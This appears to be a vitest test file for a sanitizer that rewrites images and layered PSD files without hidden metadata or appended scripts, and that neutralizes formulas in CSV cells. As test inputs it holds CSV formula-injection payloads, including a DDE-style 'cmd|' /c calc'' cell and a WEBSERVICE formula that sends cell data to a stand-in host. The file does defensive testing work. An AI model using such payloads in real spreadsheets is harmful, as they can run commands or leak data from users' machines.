import { execFileSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { crc32, deflateSync, inflateSync } from 'node:zlib';
import { initializeCanvas, readPsd, writePsdUint8Array, type Psd } from 'ag-psd';
import jpeg from 'jpeg-js';
import { PNG } from 'pngjs';
import { afterAll, expect, it } from 'vitest';

import { joinPsd, splitPsd, withWholePicture } from '@/lib/automation/programBox/kit/container';
import { encodeTiff } from '@/lib/export/tiff';
import { encodeWebpLossless } from '@/lib/export/webpLossless';
import { extractImageDensityFromBytes } from '@/lib/image/density';

import { takeForPerson, withoutFormulas } from './forPerson';

const at = realpathSync(mkdtempSync(join(tmpdir(), 'for-person-')));
mkdirSync(join(at, 'to'));
afterAll(() => { rmSync(at, { recursive: true, force: true }); });
/** What the person gets of it, or why nothing. */
async function taken(name: string, what: Uint8Array | string): Promise<Buffer | string> {
  writeFileSync(join(at, name), what);
  const one = await takeForPerson(join(at, name), join(at, 'to', name));
  return 'why' in one ? one.why : readFileSync(join(at, 'to', name));
}
const MARK = 'marker-of-the-program', WIDTH = 8, HEIGHT = 4, data = Buffer.from(Array.from({ length: WIDTH * HEIGHT }, (_, n) => [n * 7, 255 - n * 3, 90, n % 3 ? 255 : 40]).flat());
const chunk = (name: string, body: Uint8Array): Buffer => { const own = Buffer.concat([Buffer.from(name), body]), out = Buffer.alloc(own.length + 8); out.writeUInt32BE(body.length); own.copy(out, 4); out.writeUInt32BE(crc32(own), own.length + 4); return out; };
const png = PNG.sync.write(Object.assign(new PNG({ width: WIDTH, height: HEIGHT }), { data })), SIGN = png.subarray(0, 8), SCRIPT = Buffer.from(`#!/bin/sh\necho ${MARK}\n`);

it('hands over the pixels of a picture and none of its other bytes', async () => {
  const carried = Buffer.concat([png.subarray(0, 33), chunk('tEXt', Buffer.from(`Comment\0${MARK}`)), chunk('iCCP', Buffer.concat([Buffer.from('own\0\0'), deflateSync(Buffer.from(MARK.repeat(20)))])), png.subarray(33)]);
  const made = await taken('carried.png', carried) as Buffer, read = PNG.sync.read(made);
  expect([read.width, read.height, read.data.equals(data), made.includes(MARK), made.includes('iCCP')]).toEqual([WIDTH, HEIGHT, true, false, true]);
  const ended = await taken('tail.png', Buffer.concat([png.subarray(0, 33), chunk('tEXt', Buffer.from(`Comment\0${MARK}`)), png.subarray(33), SCRIPT])) as Buffer;
  expect([PNG.sync.read(ended).data.equals(data), ended.includes(MARK), ended.includes('sRGB')]).toEqual([true, false, true]);
  const photo = jpeg.encode({ width: WIDTH, height: HEIGHT, data }, 95).data, noted = Buffer.concat([photo.subarray(0, 2), Buffer.from([0xff, 0xfe, 0, MARK.length + 2]), Buffer.from(MARK), photo.subarray(2), SCRIPT]), again = await taken('noted.jpg', noted) as Buffer;
  expect([jpeg.decode(again).width, again.includes(MARK)]).toEqual([WIDTH, false]);
});

it('writes every kind anew also where the compiler of the command is gone, as after Ctrl-C in a terminal', () => {
  const picture = { width: WIDTH, height: HEIGHT, data: new Uint8Array(data) }, photo = jpeg.encode({ width: WIDTH, height: HEIGHT, data }, 95).data, own = (name: string): string => JSON.stringify(join(import.meta.dirname, name)), files = {
    'one.png': png, 'photo.png': photo, 'photo.jpg': photo, 'exact.webp': encodeWebpLossless(picture), 'page.tiff': encodeTiff(picture, { compression: 'packbits' }), 'page.psd': writePsdUint8Array({ width: WIDTH, height: HEIGHT, children: [] }),
  };
  // It loads only what lies in the folder of the project.
  const root = join(import.meta.dirname, '../../..'), child = (mkdirSync(join(root, '.tmp'), { recursive: true }), mkdtempSync(join(root, '.tmp/gone-')));
  mkdirSync(join(at, 'gone'));
  for (const [name, bytes] of Object.entries(files)) writeFileSync(join(at, 'gone', name), bytes);
  writeFileSync(join(child, 'gone.ts'), `import { execFileSync } from 'node:child_process';
    import { loadWriters } from ${own('anewPicture.ts')}; import { takeForPerson } from ${own('forPerson.ts')};
    await loadWriters();
    for (const pid of execFileSync('/usr/bin/pgrep', ['-P', String(process.pid)], { encoding: 'utf8' }).split('\\n').filter(Boolean)) try { process.kill(Number(pid), 'SIGINT'); } catch { /* That was pgrep. */ }
    await new Promise((done) => { setTimeout(done, 200); });
    for (const name of ${JSON.stringify(Object.keys(files))}) console.log(name, await takeForPerson(${JSON.stringify(join(at, 'gone'))} + '/' + name, ${JSON.stringify(join(at, 'to/gone'))} + '/' + name).then((one) => ('why' in one ? one.why : 'written'), (error) => String(error).slice(0, 200)));`);
  try {
    const told = execFileSync(process.execPath, [join(root, 'node_modules/vite-node/vite-node.mjs'), join(child, 'gone.ts')], { cwd: root, encoding: 'utf8' });
    expect(told.trim().split('\n')).toEqual(Object.keys(files).map((name) => `${name} written`));
  } finally { rmSync(child, { recursive: true, force: true }); }
}, 60_000);

it('keeps the print density, 16 bits and greys, and packs a JPEG about as finely as it was', async () => {
  const dense = Buffer.concat([png.subarray(0, 33), chunk('pHYs', Buffer.from([0, 0, 0x2e, 0x23, 0, 0, 0x2e, 0x23, 1])), png.subarray(33)]), rows = Buffer.from(Array.from({ length: 4 }, (_, y) => [0, y, 200, 7, y * 9]).flat()), head = Buffer.from([0, 0, 0, 2, 0, 0, 0, 4, 16, 0, 0, 0, 0]);
  const deep = Buffer.concat([SIGN, chunk('IHDR', head), chunk('IDAT', deflateSync(rows)), chunk('IEND', Buffer.alloc(0))]), made = await taken('deep.png', deep) as Buffer, at = made.indexOf('IDAT');
  expect([made.subarray(16, 29).equals(head), inflateSync(made.subarray(at + 4, at + 4 + made.readUInt32BE(at - 4))).equals(rows), extractImageDensityFromBytes(await taken('dense.png', dense) as Buffer)]).toEqual([true, true, 300]);
  const size = 256, noise = Buffer.from(Array.from({ length: size * size }, (_, n) => [(n * 7919) % 251, (n * 31) % 239, n % 256, 255]).flat()), photo = jpeg.encode({ width: size, height: size, data: noise }, 60).data;
  photo[13] = 1; photo.writeUInt16BE(300, 14); photo.writeUInt16BE(300, 16);
  const again = await taken('web.jpg', photo) as Buffer;
  expect([extractImageDensityFromBytes(again), again.length < photo.length * 1.5, again.length > photo.length * 0.5]).toEqual([300, true, true]);
});

it('hands over nothing that is no picture, or one larger than the app reads', async () => {
  const huge = Buffer.from(png); huge.writeUInt32BE(30_000, 16); huge.writeUInt32BE(30_000, 20); huge.writeUInt32BE(crc32(huge.subarray(12, 29)), 29);
  for (const [name, what] of Object.entries({ 'sign.png': Buffer.concat([SIGN, SCRIPT]), 'blob.png': Buffer.concat([SIGN, Buffer.alloc(100_000, 0x41)]), 'huge.png': huge, 'page.psd': SCRIPT, 'note.txt': 'a\0b', 'run.command': SCRIPT })) expect([name, typeof await taken(name, what)]).toEqual([name, 'string']);
});

it('writes a layered file anew, with its layers, names, words and groups, and without what it only carried', async () => {
  initializeCanvas(() => { throw new Error('No canvas is needed here.'); }, (width, height) => ({ width, height, data: new Uint8ClampedArray(width * height * 4), colorSpace: 'srgb' }) as ImageData);
  const pixels = (alpha: number) => ({ width: WIDTH, height: HEIGHT, data: new Uint8ClampedArray(data.map((value, n) => (n % 4 === 3 ? alpha : value))) });
  const page: Psd = {
    width: WIDTH, height: HEIGHT, imageData: pixels(255), linkedFiles: [{ id: '20953ddb-9391-11ec-b4f1-c15674f50bc4', name: 'in.bin', data: SCRIPT }], imageResources: { xmpMetadata: MARK, resolutionInfo: { horizontalResolution: 300, horizontalResolutionUnit: 'PPI', widthUnit: 'Inches', verticalResolution: 300, verticalResolutionUnit: 'PPI', heightUnit: 'Inches' } },
    children: [{ name: 'Ground', imageData: pixels(255) }, { name: 'Set', opened: true, children: [{ name: 'Mug', blendMode: 'multiply', opacity: 0.5, fillOpacity: 0.6, left: 0, top: 0, imageData: pixels(128) }, { name: 'Title', text: { text: 'Fresh today', style: { font: { name: 'Georgia' }, fontSize: 12 } } }] }],
  };
  const given = Buffer.from(writePsdUint8Array(page)), made = await taken('page.psd', given) as Buffer, read = (bytes: Buffer): Psd => readPsd(bytes, { useImageData: true });
  const facts = ({ children = [], imageData, imageResources }: Psd): unknown => [children.map(({ children: own, imageData: one, name }) => [name, one?.data.join(), own?.map(({ blendMode, fillOpacity, imageData: its, name: called, opacity, text }) => [called, blendMode, fillOpacity, opacity, its?.data.join(), text?.text, text?.style?.font?.name])]), imageData?.data.join(), imageResources?.resolutionInfo];
  expect(facts(read(made))).toEqual(facts(read(given)));
  expect([given.includes(MARK), made.includes(MARK)]).toEqual([true, false]);
});

it('makes words of cells that a spreadsheet would run, and leaves numbers, prices and dates', async () => {
  const plain = 'mug,-5,+3.5,"-12,40 €",- 7 %,-$4.10,+49 (30) 1234-5,-1.2e+5,-,--,2026-12-31,a=b,"x =1"\r\n"say ""=1""",12\n';
  expect(withoutFormulas(plain)).toEqual({ text: plain, cells: 0 });
  expect(withoutFormulas('=1+1,mug;@SUM(1)\t-2+3+cmd|\' /c calc\'!A0\n"=A1,""x""",+A1\n" =B1","\t=C1",\uff1dD1,- Cup')).toEqual({ text: '\'=1+1,mug;\'@SUM(1)\t\'-2+3+cmd|\' /c calc\'!A0\n"\'=A1,""x""",\'+A1\n"\' =B1","\'\t=C1",\'\uff1dD1,\'- Cup', cells: 9 });
  expect((await taken('list.csv', '\uFEFFT\u00fcr;=WEBSERVICE("http://x/"&A1)\n')).toString()).toBe('\uFEFFT\u00fcr;\'=WEBSERVICE("http://x/"&A1)\n');
  expect((await taken('note.txt', '=1+1')).toString()).toBe('=1+1');
});

it('hands over a layered file that is one pixel wide with all of its finished picture', async () => {
  const width = 1, height = 3, data = Uint8ClampedArray.from([200, 30, 90, 255, 10, 220, 90, 255, 10, 30, 240, 255]), made = await taken('thin.psd', joinPsd(withWholePicture(splitPsd(writePsdUint8Array({ width, height, imageData: { width, height, data } }, { noBackground: true })), data))) as Buffer;
  initializeCanvas(() => { throw new Error('There is no canvas here.'); }, (wide, high) => ({ width: wide, height: high, data: new Uint8ClampedArray(wide * high * 4), colorSpace: 'srgb' }) as ImageData);
  expect([...readPsd(made, { useImageData: true }).imageData!.data]).toEqual([...data]);
});
